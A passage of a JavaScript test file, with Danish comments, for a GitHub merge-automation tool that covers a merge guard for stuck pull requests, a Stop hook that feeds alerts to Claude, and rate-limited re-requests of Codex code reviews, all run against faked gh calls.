    const job = (name, conclusion, steps) => ({ run_id: 9, run_attempt: 1, name, status: 'completed', conclusion, steps });
    const step = (name, conclusion) => ({ name, status: 'completed', conclusion });
    const release = (pending, smoke) => job('Deploy live + smoke', 'success', [step('Deployment still pending', pending), step('Smoke-test prod', smoke)]);
    // Codex P1: "Deployment still pending" slutter groent, men er ikke en verificeret deploy.
    const stillPending = { run, jobs: { jobs: [release('success', 'skipped'), job('Release checks', 'success', [])] } };
    const r1 = mainVerifiedFromRuns({ headSha: sha, ciRuns: green, deploy: stillPending });
    assert.deepEqual([r1.deployState, r1.run, r1.headSha], ['pending', stillPending.run, sha], '#8665: genforespoergslen faar koerslen med');
    assert.equal(r1.ok, false);
    assert.match(r1.reason, /pending/);
    const releasedRedChecks = { run, jobs: { jobs: [release('skipped', 'success'), job('Release checks', 'failure', [])] } };
    assert.equal(mainVerifiedFromRuns({ headSha: sha, ciRuns: green, deploy: releasedRedChecks }).ok, false);
    const released = { run, jobs: { jobs: [release('skipped', 'success'), job('Release checks', 'success', [])] } };
    assert.equal(mainVerifiedFromRuns({ headSha: sha, ciRuns: green, deploy: released }).ok, true);
  });

  it('fejl i PR-listningen er fail-soft', async () => {
    const res = await run({
      argv: [], now: NOW, repoRoot: dir, out: quiet,
      readMarker: () => null, evaluate: () => { throw new Error('gh nede'); }, runQueue: () => { throw new Error('maa ikke kaldes'); },
    });
    assert.equal(res.action, 'error');
  });

  it('parseArgs', () => {
    assert.deepEqual(parseArgs(['--dry-run', '--log', '--repo', 'o/r']), { dryRun: true, log: true, repo: 'o/r' });
  });
});


describe('#8000 no ready notifications', () => {
  it('merges eligible PRs without reading webhook configuration or sending HTTP', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'autotrain-no-alert-'));
    try {
      const selected = [evalWith({ number: 81 })];
      const calls = [];
      const result = await run({
        argv: [], now: new Date('2026-11-11T12:00:00Z'), repoRoot: dir,
        env: new Proxy({}, { get() { throw new Error('must not read webhook env'); } }),
        fetchFn: () => { throw new Error('must not send HTTP'); },
        readMarker: () => null, evaluate: () => selected, reevaluate: () => selected[0],
        runQueue: ({ train }) => { calls.push(train); return 0; }, out: () => {},
      });
      assert.deepEqual(calls, [[81]]);
      assert.equal(result.action, 'queue');
      assert.equal(existsSync(join(dir, '.claude/run/merge-autotrain-state.json')), false);
    } finally { rmSync(dir, { recursive: true, force: true }); }
  });
});

// ── Merge-vagten (#8331) ────────────────────────────────────────────────────

const OLD = 'b'.repeat(40);
const GUARD_NOW = new Date('2026-11-20T12:00:00Z');
const markerComment = (sha, login = OWNER) => ({ author: { login }, body: `merge <!-- merge-autotrain: ejer-merge sha=${sha} -->` });
// En PR med ejer-markoer, vurderet med de givne checks (standard: alt groent, ejer-go-kategori).
function guardEval(overrides = {}, ctx = {}) {
  return evaluatePr(pr({ comments: [markerComment(HEAD)], ...overrides }), {
    requiredChecks: GREEN_REQUIRED, allChecks: GREEN_ALL, classification: OWNER_GO, ownerLogin: OWNER, deploy: QUIET, ...ctx,
  });
}
const minutesAgo = (m) => new Date(GUARD_NOW.getTime() - m * 60_000).toISOString();
const PENDING_REQUIRED = [{ name: 'backend-tests', bucket: 'pending' }];

describe('merge-vagt: ejer-markoer', () => {
  it('seneste markoer fra ejerens konto vinder; andre konti ignoreres', () => {
    assert.equal(latestOwnerMarkerSha([markerComment(OLD), markerComment(HEAD)], OWNER), HEAD);
    assert.equal(latestOwnerMarkerSha([markerComment(HEAD), markerComment(OLD, 'someone')], OWNER), HEAD);
    assert.equal(latestOwnerMarkerSha([markerComment(HEAD, 'someone')], OWNER), null);
    assert.equal(latestOwnerMarkerSha([], OWNER), null);
  });
  it('evaluatePr baerer markoeren, ogsaa ved tidlige afslag', () => {
    assert.equal(guardEval({ isDraft: true }).ownerMarkerSha, HEAD);
    assert.equal(evalWith().ownerMarkerSha, null);
  });
});

describe('merge-vagt: klassifikation (guardFindings)', () => {
  const one = (e, facts) => guardFindings({ evaluations: [e], ciFacts: facts ? { [e.number]: facts } : {}, now: GUARD_NOW });

  it('eligible PR og PR uden markoer giver intet fund', () => {
    const eligible = guardEval();
    assert.equal(eligible.eligible, true);
    assert.deepEqual(one(eligible), []);
    assert.deepEqual(one(evalWith({ isDraft: true })), []);
  });
  it('markoer paa gammelt commit (fx efter merge af main)', () => {
    const [f] = one(guardEval({ comments: [markerComment(OLD.slice(0, 7))] }));
    assert.equal(f.reason, REASON.STALE_MARKER);
    assert.match(f.detail, /bbbbbbb/);
  });
  it('CI ikke startet: ingen hoved-CI-koersel og hovedet er over 15 min gammelt', () => {
    const e = guardEval({}, { requiredChecks: PENDING_REQUIRED });
    assert.equal(needsCiFacts(e), true);
    assert.equal(one(e, { ciRuns: 0, headCommittedAt: minutesAgo(40) })[0].reason, REASON.CI_NOT_STARTED);
    // Nyt hoved (under fristen), koersel findes, eller ukendt commit-tid: ingen genstart.
    assert.equal(one(e, { ciRuns: 0, headCommittedAt: minutesAgo(5) })[0].reason, REASON.PENDING);
    assert.equal(one(e, { ciRuns: 1, headCommittedAt: minutesAgo(40) })[0].reason, REASON.PENDING);
    assert.equal(one(e, { ciRuns: 0, headCommittedAt: '' })[0].reason, REASON.PENDING);
    assert.equal(one(e)[0].reason, REASON.PENDING);
  });
  it('roede checks med navne, review mangler, konflikt, kladde, andet', () => {
    const red = one(guardEval({}, { requiredChecks: [{ name: 'backend-tests', bucket: 'fail' }] }))[0];
    assert.equal(red.reason, REASON.RED);
    assert.match(red.detail, /backend-tests/);
    const review = [{ name: 'review-gate', bucket: 'fail', event: 'review-gate-status-verified', startedAt: '2026-11-20T10:00:00Z' }];
    assert.equal(one(guardEval({}, { allChecks: review }))[0].reason, REASON.REVIEW);
    assert.equal(one(guardEval({ mergeable: 'CONFLICTING' }))[0].reason, REASON.CONFLICT);
    assert.equal(one(guardEval({ isDraft: true }))[0].reason, REASON.DRAFT);
    assert.equal(one(guardEval({ labels: [{ name: 'hold' }] }))[0].reason, REASON.OTHER);
  });
  it('roede checks paa et gammelt hoved meldes som roede checks (de skal rettes foer nyt go)', () => {
    const e = guardEval({ comments: [markerComment(OLD)] }, { requiredChecks: [{ name: 'gitleaks', bucket: 'fail' }] });
    assert.equal(one(e)[0].reason, REASON.RED);
  });
});

describe('merge-vagt: taeller, nulstilling og alerts', () => {
  const finding = (pr, reason, extra = {}) => ({ pr, title: `PR ${pr}`, headSha: HEAD, reason, detail: '', ...extra });
  const t1 = new Date('2026-11-20T10:00:00Z');
  const t2 = new Date('2026-11-20T10:20:00Z');
  const t3 = new Date('2026-11-20T10:40:00Z');

  it('samme aarsag taeller op og bevarer since; alert foerst efter 2 koersler', () => {
    const s1 = nextGuardState(null, [finding(1, REASON.STALE_MARKER)], { now: t1, openNumbers: [1] });
    assert.equal(s1.entries[1].count, 1);
    assert.deepEqual(s1.alerts, []);
    const s2 = nextGuardState(s1, [finding(1, REASON.STALE_MARKER)], { now: t2, openNumbers: [1] });
    assert.equal(ALERT_AFTER_RUNS, 2);
    assert.equal(s2.entries[1].count, 2);
    assert.equal(s2.entries[1].since, t1.toISOString());
    assert.equal(s2.alerts.length, 1);
    assert.equal(s2.alerts[0].pr, 1);
    assert.equal(s2.alerts[0].since, t1.toISOString());
    assert.match(s2.alerts[0].suggestion, /markoer/);
  });
  it('ny aarsag starter forfra; PR uden fund (eligible/lukket/merget) nulstilles', () => {
    const s1 = nextGuardState(null, [finding(1, REASON.STALE_MARKER), finding(2, REASON.RED)], { now: t1, openNumbers: [1, 2] });
    const s2 = nextGuardState(s1, [finding(1, REASON.REVIEW), finding(2, REASON.RED)], { now: t2, openNumbers: [1, 2] });
    assert.equal(s2.entries[1].count, 1);
    assert.equal(s2.entries[1].since, t2.toISOString());
    assert.equal(s2.entries[2].count, 2);
    const s3 = nextGuardState(s2, [finding(1, REASON.REVIEW)], { now: t3, openNumbers: [1] });
    assert.equal(s3.entries[2], undefined);
    assert.deepEqual(s3.alerts.map((a) => a.pr), [1]);
  });
  it('checks der afventer giver aldrig alert', () => {
    let s = null;
    for (const now of [t1, t2, t3]) s = nextGuardState(s, [finding(3, REASON.PENDING)], { now, openNumbers: [3] });
    assert.equal(s.entries[3].count, 3);
    assert.deepEqual(s.alerts, []);
  });
  it('genstart kun een gang pr. hoved-SHA; nyt hoved maa genstartes igen', () => {
    const f = finding(4, REASON.CI_NOT_STARTED);
    assert.equal(restartCandidates([f], null).length, 1);
    assert.equal(restartCandidates([f], { restarts: { 4: { headSha: HEAD } } }).length, 0);
    assert.equal(restartCandidates([{ ...f, headSha: OLD }], { restarts: { 4: { headSha: HEAD } } }).length, 1);
    assert.equal(restartCandidates([finding(4, REASON.RED)], null).length, 0);
  });
  it('genstarten huskes, selv naar PR\'en en koersel ikke kunne vurderes; kun meget gamle ryddes', () => {
    const prev = { restarts: { 4: { headSha: HEAD, at: '2026-11-20T09:00:00Z' }, 5: { headSha: HEAD, at: '2026-09-01T09:00:00Z' } } };
    const s = nextGuardState(prev, [], { now: t1, openNumbers: [] });
    assert.deepEqual(Object.keys(s.restarts), ['4']);
    assert.equal(restartCandidates([finding(4, REASON.CI_NOT_STARTED)], s).length, 0);
  });
  it('fejlet genaabning bliver i alerts, til PR\'en ses aaben igen', () => {
    const failed = { pr: 6, reason: REASON.REOPEN_FAILED, since: t1.toISOString() };
    const s1 = nextGuardState({ reopenFailed: { 6: failed } }, [], { now: t2, openNumbers: [] });
    assert.deepEqual(s1.alerts.map((a) => a.reason), [REASON.REOPEN_FAILED]);
    const s2 = nextGuardState(s1, [], { now: t3, openNumbers: [6] });
    assert.deepEqual(s2.alerts, []);
  });
  it('review-gate i koe er "afventer", ikke "review mangler"', () => {
    const queued = [{ name: 'review-gate', bucket: 'pending', event: 'review-gate-status-verified', startedAt: '2026-11-20T10:00:00Z' }];
    const [f] = guardFindings({ evaluations: [guardEval({}, { allChecks: queued })], now: GUARD_NOW });
    assert.equal(f.reason, REASON.PENDING);
  });
});

describe('merge-vagt: runMergeGuard (gh injiceret)', () => {
  const dir = mkdtempSync(join(tmpdir(), 'merge-guard-'));
  after(() => rmSync(dir, { recursive: true, force: true }));

  // Falsk gh: ingen CI-koersel, hovedet committet for 40 min siden; close/reopen registreres.
  function fakeGh({ reopenFails = false } = {}) {
    const calls = [];
    const gh = (args) => {
      calls.push(args.slice(0, 2).join(' '));
      if (args[0] === 'run') return { status: 0, stdout: '[]', stderr: '' };
      if (args[0] === 'api') return { status: 0, stdout: `${minutesAgo(40)}\n`, stderr: '' };
      if (args[1] === 'reopen' && reopenFails) return { status: 1, stdout: '', stderr: 'nej' };
      return { status: 0, stdout: '', stderr: '' };
    };
    return { gh, calls };
  }
  const stuck = () => [guardEval({ number: 8495, title: 'chore(deps): noget' }, { requiredChecks: PENDING_REQUIRED })];

  it('CI ikke startet: luk+genaabn een gang, alert ved anden koersel, ingen ny genstart paa samme SHA', () => {
    const file = join(dir, 'g1.json');
    const lines = [];
    const a = fakeGh();
    const r1 = runMergeGuard({ evaluations: stuck(), repo: 'o/r', now: GUARD_NOW, gh: a.gh, file, log: (l) => lines.push(l) });
    assert.deepEqual(a.calls.filter((c) => c.startsWith('pr ')), ['pr close', 'pr reopen']);
    assert.equal(r1.state.restarts[8495].headSha, HEAD);
    assert.deepEqual(r1.state.alerts, []);
    assert.ok(lines.some((l) => /MERGE-VAGT: #8495 lukket\+genaabnet/.test(l)));

    const b = fakeGh();
    const later = new Date(GUARD_NOW.getTime() + 20 * 60_000);
    const r2 = runMergeGuard({ evaluations: stuck(), repo: 'o/r', now: later, gh: b.gh, file, log: (l) => lines.push(l) });
    assert.deepEqual(b.calls.filter((c) => c.startsWith('pr ')), [], 'samme SHA genstartes aldrig igen');
    assert.equal(r2.state.alerts.length, 1);
    assert.equal(r2.state.alerts[0].reason, REASON.CI_NOT_STARTED);
    assert.ok(lines.some((l) => /^ {2}MERGE-VAGT: #8495 /.test(l)));
    assert.equal(JSON.parse(readFileSync(file, 'utf8')).alerts[0].pr, 8495);
  });

  it('dry-run: ingen genstart og ingen tilstand', () => {
    const file = join(dir, 'g2.json');
    const a = fakeGh();
    runMergeGuard({ evaluations: stuck(), repo: 'o/r', now: GUARD_NOW, gh: a.gh, file, dryRun: true });
    assert.deepEqual(a.calls.filter((c) => c.startsWith('pr ')), []);
    assert.equal(existsSync(file), false);
  });

  it('fejlet genaabning giver alert med det samme', () => {
    const a = fakeGh({ reopenFails: true });
    const r = runMergeGuard({ evaluations: stuck(), repo: 'o/r', now: GUARD_NOW, gh: a.gh, file: join(dir, 'g3.json') });
    assert.deepEqual(a.calls.filter((c) => c.startsWith('pr ')), ['pr close', 'pr reopen', 'pr reopen']);
    assert.equal(r.state.alerts[0].reason, REASON.REOPEN_FAILED);
    assert.equal(r.state.restarts[8495].ok, false);
  });

  it('henter kun CI-fakta for PR\'er med markoer og ikke-groenne checks', () => {
    const a = fakeGh();
    runMergeGuard({ evaluations: [guardEval({ number: 1 }), guardEval({ number: 2, comments: [markerComment(OLD)] }), evalWith({ number: 3 })], repo: 'o/r', now: GUARD_NOW, gh: a.gh, file: join(dir, 'g4.json') });
    assert.deepEqual(a.calls, []);
  });

  it('run() kalder vagten med vurderingerne, og en vagt-fejl stopper ikke toget', async () => {
    const seen = [];
    const res = await run({
      argv: ['--dry-run'], now: GUARD_NOW, repoRoot: dir, out: () => {},
      readMarker: () => null, evaluate: () => [evalWith({ number: 11 })],
      guard: (opts) => { seen.push(opts); throw new Error('vagt nede'); },
    });
    assert.equal(res.action, 'dry-run');
    assert.equal(seen.length, 1);
    assert.equal(seen[0].dryRun, true);
    assert.deepEqual(seen[0].evaluations.map((e) => e.number), [11]);
  });
});

describe('merge-vagt: Stop-hooken (check-now-md.sh)', () => {
  const state = (updatedAt) => nextGuardState(
    nextGuardState(null, [{ pr: 8315, title: 'fix: noget', headSha: HEAD, reason: REASON.STALE_MARKER, detail: 'markoer bbbbbbb, hoved aaaaaaa' }], { now: new Date('2026-11-20T09:40:00Z') }),
    [{ pr: 8315, title: 'fix: noget', headSha: HEAD, reason: REASON.STALE_MARKER, detail: 'markoer bbbbbbb, hoved aaaaaaa' }],
    { now: new Date(updatedAt) },
  );

  it('hookLines: een linje pr. alert med stabil noegle; gammel tilstand ignoreres', () => {
    const s = state('2026-11-20T10:00:00Z');
    const lines = hookLines(s, { now: new Date('2026-11-20T10:05:00Z') });
    assert.equal(lines.length, 1);
    const [key, text] = lines[0].split('\t');
    assert.equal(key, 'merge-guard:8315:gammel-markoer:2026-11-20T09:40:00.000Z');
    assert.match(text, /^MERGE-VAGT: #8315 /);
    assert.match(text, /Spoerg ejeren nu/);
    assert.deepEqual(hookLines(s, { now: new Date('2026-11-20T23:00:00Z') }), []);
    assert.deepEqual(hookLines(null, { now: new Date('2026-11-20T10:05:00Z') }), []);
  });

  it('hooken giver Claude alert-linjen, og tier ved stop_hook_active', () => {
    const dir = mkdtempSync(join(tmpdir(), 'guard-hook-'));
    try {
      assert.equal(spawnSync('git', ['init', '-q'], { cwd: dir }).status, 0);
      const file = join(dir, 'merge-guard.json');
      writeFileSync(file, JSON.stringify(state('2026-11-20T10:00:00Z')));
      const hook = fileURLToPath(new URL('./check-now-md.sh', import.meta.url)).replaceAll('\\', '/');
      const env = { ...process.env, HOME: dir, USERPROFILE: dir, MERGE_GUARD_FILE: file, CHECK_NOW_MD_NOW_EPOCH: String(Date.parse('2026-11-20T10:05:00Z') / 1000) };
      const runHook = (input) => {
        const res = spawnSync('bash', [hook], { cwd: dir, input, encoding: 'utf8', env, timeout: 60_000 });
        assert.equal(res.status, 0, res.stderr);
        return res.stdout.trim();
      };
      assert.match(JSON.parse(runHook('')).hookSpecificOutput.additionalContext, /MERGE-VAGT: #8315 /);
      assert.equal(runHook('{"stop_hook_active": true}'), '');
    } finally { rmSync(dir, { recursive: true, force: true }); }
  });
});

// ── Gen-bestilling af Codex-review (#7654) ──────────────────────────────────

const CODEX_BOT = 'chatgpt-codex-connector';
const OLD_HEAD = 'c'.repeat(40);
const RR_NOW = new Date('2026-11-23T12:00:00Z');
const rrAgo = (m) => new Date(RR_NOW.getTime() - m * 60_000).toISOString();
const HEAD_AT = rrAgo(120);

const codexSummary = (sha, status = 'Completed') => ({
  author: `${CODEX_BOT}[bot]`,
  body: `<!-- codex-pull-request-review-summary -->\n| Review | Status | Commit |\n|---|---|---|\n| Code Review | ${status} | \`${sha.slice(0, 10)}\` |`,
  createdAt: rrAgo(300),
});
const userRequest = (minutesAgo) => ({ author: OWNER, body: '@codex review', createdAt: rrAgo(minutesAgo) });
const codexError = (minutesAgo) => ({ author: `${CODEX_BOT}[bot]`, body: 'Codex hit a problem. Something went wrong. Try again later by commenting "@codex review".', createdAt: rrAgo(minutesAgo) });
const gateComment = { author: 'github-actions[bot]', body: '<!-- review-gate -->\nCodex-review gaelder et aeldre commit: kommenter `@codex review`', createdAt: rrAgo(10) };

function decide(overrides = {}) {
  return decideCodexRerequest({ comments: [], reviews: [], headSha: HEAD, headCommittedAt: HEAD_AT, isDraft: false, author: 'dev', now: RR_NOW, ...overrides });
}

describe('#7654 decideCodexRerequest', () => {
  it('stale review: Codex har kun reviewet et aeldre hoved og ingen har bestilt et nyt -> bestiller', () => {
    const res = decide({ comments: [codexSummary(OLD_HEAD)] });
    assert.equal(res.request, true);
  });

  it('intet review overhovedet paa hovedet -> bestiller', () => {
    assert.equal(decide().request, true);
  });

  it('allerede bestilt efter hovedets commit -> intet (idempotent pr. hoved)', () => {
    const res = decide({ comments: [codexSummary(OLD_HEAD), userRequest(30)] });
    assert.equal(res.request, false);
    assert.match(res.reason, /allerede bestilt/);
  });

  it('en bestilling FOER hovedets commit daekker ikke det nye hoved', () => {
    assert.equal(decide({ comments: [codexSummary(OLD_HEAD), userRequest(200)] }).request, true);
  });

  it('review-gatens egen kommentar der naevner @codex review er ikke en bestilling', () => {
    assert.equal(decide({ comments: [gateComment] }).request, true);
  });

  it('Codex citerer selv "@codex review" i en fejlbesked: det er ikke en bestilling', () => {
    const quoted = { ...codexError(5), body: '@codex review er bestilt. Something went wrong.' };
    assert.equal(decide({ comments: [quoted] }).request, true, 'ingen ægte bestilling endnu');
  });

  it('draft -> intet, uanset review-tilstand', () => {
    assert.equal(decide({ isDraft: true, comments: [codexSummary(OLD_HEAD)] }).request, false);
  });

  it('Codex har reviewet hovedet, eller kører nu -> intet', () => {
    assert.equal(decide({ comments: [codexSummary(HEAD)] }).request, false);
    assert.equal(decide({ comments: [codexSummary(HEAD, 'In progress')] }).request, false);
    const review = { author: `${CODEX_BOT}[bot]`, body: 'Codex Review: Didn\'t find any major issues.', commit: HEAD, submittedAt: rrAgo(5) };
    assert.equal(decide({ reviews: [review] }).request, false);
  });

  it('Dependabot er undtaget fra Codex-kravet', () => {
    assert.equal(decide({ author: 'dependabot[bot]' }).request, false);
    assert.equal(decide({ author: 'app/dependabot' }).request, false);
  });

  it('ukendt hovedtidspunkt: bestiller ikke (fail-safe)', () => {
    assert.equal(decide({ headCommittedAt: '' }).request, false);
  });

  it('Something went wrong efter bestillingen: hoejst een ny bestilling i timen', () => {
    const base = [codexSummary(OLD_HEAD), userRequest(40), codexError(38)];
    const early = decide({ comments: base });
    assert.equal(early.request, false);
    assert.match(early.reason, /inden for den seneste time/);
    const late = decide({ comments: [codexSummary(OLD_HEAD), userRequest(61), codexError(59)] });
    assert.equal(late.request, true);
    assert.match(late.reason, /fejlede/);
    assert.equal(CODEX_RETRY_MS, 60 * 60_000);
  });

  it('Something went wrong som review-svar taeller ogsaa', () => {
    const review = { author: `${CODEX_BOT}[bot]`, body: 'Something went wrong.', commit: null, submittedAt: rrAgo(59) };
    assert.equal(decide({ comments: [userRequest(61)], reviews: [review] }).request, true);
  });

  it('koerer-resume paa hovedet + fejlbesked nyere end bestillingen: gen-bestiller efter en time (Codex P2)', () => {
    const running = codexSummary(HEAD, 'In progress');
    const late = decide({ comments: [running, userRequest(61), codexError(59)] });
    assert.equal(late.request, true);
    assert.match(late.reason, /fejlede/);
    const early = decide({ comments: [running, userRequest(40), codexError(38)] });
    assert.equal(early.request, false);
    assert.match(early.reason, /inden for den seneste time/);
    // Uden fejl, eller med en fejl FOER bestillingen, koerer reviewet stadig.
    assert.match(decide({ comments: [running, userRequest(61)] }).reason, /koerer/);
    assert.match(decide({ comments: [running, codexError(90), userRequest(61)] }).reason, /koerer/);
  });

  it('en ny bestilling efter fejlen: ingen yderligere, til naeste fejl + en time', () => {
    const comments = [codexSummary(OLD_HEAD), userRequest(120 - 1), codexError(100), userRequest(5)];
    assert.equal(decide({ comments, headCommittedAt: rrAgo(130) }).request, false);
  });

  it('togets egen bestilling er bundet til hoved-SHA\'en, ikke til commit-tiden (Codex P2)', () => {
    const own = (sha, minutesAgo, login = OWNER) => ({ author: login, body: codexRequestBody(sha), createdAt: rrAgo(minutesAgo) });
    const opts = { ownerLogin: OWNER, comments: [] };
    // Et allerede oprettet commit pushes efter bestillingen paa det forrige hoved: committer-datoen ligger FOER den gamle bestilling.
    assert.equal(decide({ ...opts, headCommittedAt: rrAgo(300), comments: [own(OLD_HEAD, 30)] }).request, true, 'bestilling paa gammelt hoved daekker ikke');
    // Fremtidsdateret hoved: bestillingen er "foer" hovedet efter tid, men bundet til SHA'en, saa ingen gentagelse.
    const future = decide({ ...opts, headCommittedAt: new Date(RR_NOW.getTime() + 86_400_000).toISOString(), comments: [own(HEAD, 30)] });
    assert.equal(future.request, false);
    assert.match(future.reason, /allerede bestilt/);
    // En markoer fra en anden konto er ikke togets: den behandles som en manuel bestilling (tidsregel).
    assert.equal(decide({ ...opts, comments: [own(HEAD, 200, 'someone')] }).request, true, 'foer hovedets commit og ikke fra ejeren');
    assert.equal(decide({ ...opts, comments: [own(HEAD, 30, 'someone')] }).request, false, 'efter hovedets commit taeller som manuel bestilling');
  });

  it('en fejl fra et AELDRE hoved udloeser ikke noget', () => {
    const comments = [codexError(500), userRequest(30)];
    assert.equal(decide({ comments }).request, false);
  });

  it('en fejlet summary paa hovedet bestilles igen, men hoejst en gang i timen', () => {
    assert.equal(decide({ comments: [codexSummary(HEAD, 'Failed'), userRequest(30)] }).request, false);
    assert.equal(decide({ comments: [codexSummary(HEAD, 'Failed'), userRequest(70)] }).request, true);
    assert.equal(decide({ comments: [codexSummary(HEAD, 'Failed')] }).request, true, 'ingen bestilling efter hovedet');
  });
});

describe('#7654 codexReviewCandidates', () => {
  const marker = { comments: [markerComment(HEAD)] };
  const notReady = (overrides = {}, ctx = {}) => evalWith(overrides, { allChecks: [{ name: 'review-gate', bucket: 'fail', event: 'review-gate-status-verified', startedAt: '2026-11-04T10:00:00Z' }], ...ctx });
  const numbers = (evs) => codexReviewCandidates(evs).map((e) => e.number);

  it('evaluatePr bevarer kategorien, naar review-gaten er roed (forudsaetning for lavrisiko-udvaelgelsen)', () => {
    const e = notReady({ number: 1 });
    assert.equal(e.ready, false);
    assert.equal(e.category, 'c');
  });

  it('staaende kategori eller ejer-markoer, ikke klar; alt andet udelukkes', () => {
    const evs = [
      notReady({ number: 1 }),
      notReady({ number: 2, ...marker }, { classification: OWNER_GO }),
      notReady({ number: 3 }, { classification: OWNER_GO }),
      evalWith({ number: 4 }),
      notReady({ number: 5, isDraft: true, ...marker }),
      notReady({ number: 6, mergeable: 'CONFLICTING', ...marker }),
      notReady({ number: 7, labels: ['hold'], ...marker }),
      notReady({ number: 8, mergeable: 'UNKNOWN', ...marker }),
      notReady({ number: 9, mergeable: 'UNKNOWN' }, { classification: null }), // som evaluateOne: tidlig afslag klassificerer ikke
    ];
    assert.deepEqual(numbers(evs), [1, 2, 8]);
  });
});

// Fake gh for REST-kaldene; kommentaren der skrives, bliver en rigtig kommentar paa PR'en.
function fakeReviewGh(prs) {
  const posted = [];
  const calls = [];
  const state = new Map(Object.entries(prs).map(([n, v]) => [Number(n), { draft: false, head: HEAD, author: 'dev', headAt: HEAD_AT, comments: [], reviews: [], ...v }]));
  const prOf = (path) => state.get(Number(/(?:pulls|issues)\/(\d+)/.exec(path)?.[1]));
  const gh = {
    json(args) {
      calls.push(args.join(' '));
      const path = args.find((a) => a.startsWith('repos/'));
      const p = prOf(path);
      if (!p) throw new Error('gh: 404');
      if (p.fail) throw new Error('gh nede');
      if (/\/issues\/\d+\/comments/.test(path)) return [p.comments.map((c) => ({ user: { login: c.author }, body: c.body, created_at: c.createdAt }))];
      if (/\/pulls\/\d+\/reviews/.test(path)) return [p.reviews.map((r) => ({ user: { login: r.author }, body: r.body, commit_id: r.commit, submitted_at: r.submittedAt }))];
      return { draft: p.draft, head: { sha: p.head }, user: { login: p.author } };
    },
    text(args) {
      calls.push(args.join(' '));
      if (args[0] === 'pr' && args[1] === 'comment') {
        const n = Number(args[2]);
        posted.push({ n, body: args[args.indexOf('--body') + 1], args });
        state.get(n).comments.push({ author: OWNER, body: args[args.indexOf('--body') + 1], createdAt: RR_NOW.toISOString() });
        return '';
      }
      const sha = /commits\/([0-9a-f]{40})/.exec(args[1])?.[1];
      const p = [...state.values()].find((v) => v.head === sha);
      return `${p?.headAt ?? ''}\n`;
    },
  };
  return { gh, posted, calls, state };
}

describe('#7654 requestStaleCodexReviews (gh injiceret)', () => {
  const stale = (n, overrides = {}) => evalWith({ number: n, ...overrides }, { allChecks: [{ name: 'review-gate', bucket: 'fail', event: 'review-gate-status-verified', startedAt: '2026-11-04T10:00:00Z' }] });

  it('stale review: skriver EN @codex review, logger linjen, og flytter aldrig en markoer', () => {
    const f = fakeReviewGh({ 10: { comments: [codexSummary(OLD_HEAD), markerComment(OLD)] } });
    const lines = [];
    const res = requestStaleCodexReviews({ evaluations: [stale(10, { comments: [markerComment(OLD)] })], repo: 'o/r', now: RR_NOW, gh: f.gh, log: (l) => lines.push(l) });
    assert.deepEqual(res, [10]);
    assert.equal(f.posted.length, 1);
    assert.ok(f.posted[0].body.startsWith(CODEX_REQUEST_COMMENT), 'bestillingen starter med @codex review');
    assert.equal(f.posted[0].body, codexRequestBody(HEAD), 'bundet til hoved-SHA\'en');
    assert.ok(f.posted[0].args.includes('--repo') && f.posted[0].args.includes('o/r'));
    assert.ok(lines.some((l) => l.includes(`gen-bestilt review: #10 (HEAD ${HEAD.slice(0, 7)})`)), lines.join('\n'));
    // Eneste skrivning er selve kommentaren: ingen markoer-tekst, ingen labels, ingen luk/genaabn.
    const prCalls = f.calls.filter((c) => /^pr /.test(c));
    assert.equal(prCalls.length, 1);
    assert.match(prCalls[0], /^pr comment 10 --repo o\/r --body @codex review\r?\n\r?\n<!-- merge-autotrain: codex-review-request sha=a{40} -->$/);
  });

  it('allerede bestilt efter hovedet: intet; et nyt kald er idempotent efter den foerste bestilling', () => {
    const f = fakeReviewGh({ 11: { comments: [codexSummary(OLD_HEAD)] }, 12: { comments: [codexSummary(OLD_HEAD), userRequest(10)] } });
    const evs = [stale(11), stale(12)];
    assert.deepEqual(requestStaleCodexReviews({ evaluations: evs, repo: 'o/r', now: RR_NOW, gh: f.gh }), [11]);
    assert.deepEqual(requestStaleCodexReviews({ evaluations: evs, repo: 'o/r', now: new Date(RR_NOW.getTime() + 20 * 60_000), gh: f.gh }), []);
    assert.equal(f.posted.length, 1);
  });

  it('draft: ingen kommentar (ogsaa naar GitHub siger draft, selvom listen sagde klar)', () => {
    const f = fakeReviewGh({ 13: { draft: true, comments: [codexSummary(OLD_HEAD)] } });
    assert.deepEqual(requestStaleCodexReviews({ evaluations: [stale(13)], repo: 'o/r', now: RR_NOW, gh: f.gh }), []);
    assert.equal(f.posted.length, 0);
    // En draft i selve vurderingen er aldrig kandidat og giver ingen gh-kald.
    const g = fakeReviewGh({});
    requestStaleCodexReviews({ evaluations: [evalWith({ number: 14, isDraft: true })], repo: 'o/r', now: RR_NOW, gh: g.gh });
    assert.deepEqual(g.calls, []);
  });

  it('Something went wrong: een bestilling, saa ingen mere foer der er gaaet en time', () => {
    const f = fakeReviewGh({ 15: { comments: [codexSummary(OLD_HEAD), userRequest(40), codexError(38)] } });
    const evs = [stale(15)];
    assert.deepEqual(requestStaleCodexReviews({ evaluations: evs, repo: 'o/r', now: RR_NOW, gh: f.gh }), []);
    const later = new Date(RR_NOW.getTime() + 25 * 60_000);
    assert.deepEqual(requestStaleCodexReviews({ evaluations: evs, repo: 'o/r', now: later, gh: f.gh }), [15]);
    f.state.get(15).comments.push({ ...codexError(0), createdAt: new Date(later.getTime() + 60_000).toISOString() });
    assert.deepEqual(requestStaleCodexReviews({ evaluations: evs, repo: 'o/r', now: new Date(later.getTime() + 30 * 60_000), gh: f.gh }), []);
    assert.deepEqual(requestStaleCodexReviews({ evaluations: evs, repo: 'o/r', now: new Date(later.getTime() + 65 * 60_000), gh: f.gh }), [15]);
    assert.equal(f.posted.length, 2);
  });

  it('dry-run: logger hvad der ville ske, skriver intet', () => {
    const f = fakeReviewGh({ 16: { comments: [codexSummary(OLD_HEAD)] } });
    const lines = [];
    const res = requestStaleCodexReviews({ evaluations: [stale(16)], repo: 'o/r', now: RR_NOW, dryRun: true, gh: f.gh, log: (l) => lines.push(l) });
    assert.deepEqual(res, []);
    assert.equal(f.posted.length, 0);
    assert.ok(lines.some((l) => /DRY-RUN: ville gen-bestille review: #16/.test(l)));
  });

  it('en PR der fejler stopper ikke de andre (fail-soft)', () => {
    const f = fakeReviewGh({ 17: { fail: true }, 18: { comments: [codexSummary(OLD_HEAD)] } });
    const lines = [];
    const res = requestStaleCodexReviews({ evaluations: [stale(17), stale(18)], repo: 'o/r', now: RR_NOW, gh: f.gh, log: (l) => lines.push(l) });
    assert.deepEqual(res, [18]);
    assert.ok(lines.some((l) => /#17: gen-bestilling af review fejlede/.test(l)));
  });

  it('Codex har allerede reviewet hovedet: intet', () => {
